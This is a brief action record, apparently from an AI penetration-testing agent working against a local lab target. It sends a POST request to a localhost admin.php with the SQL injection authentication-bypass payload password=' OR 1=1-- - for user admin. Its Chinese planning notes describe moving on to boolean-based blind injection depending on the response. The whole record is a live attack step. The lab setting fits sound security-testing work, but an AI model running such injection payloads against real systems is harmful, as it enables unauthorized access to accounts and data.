# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 与基线一致则转布尔盲注, 有差异则固定password注入点","directly_call_identifier":"password_param_auth_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin\u0026password=' OR 1=1-- -","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/admin.php"},"identifier":"probe_password_param_injection","next_movements":[{"content":"转测 password 参数注入点（password=' OR 1=1-- -，username=admin）","id":"probe_password_param","op":"doing"}],"server_name":""}
```

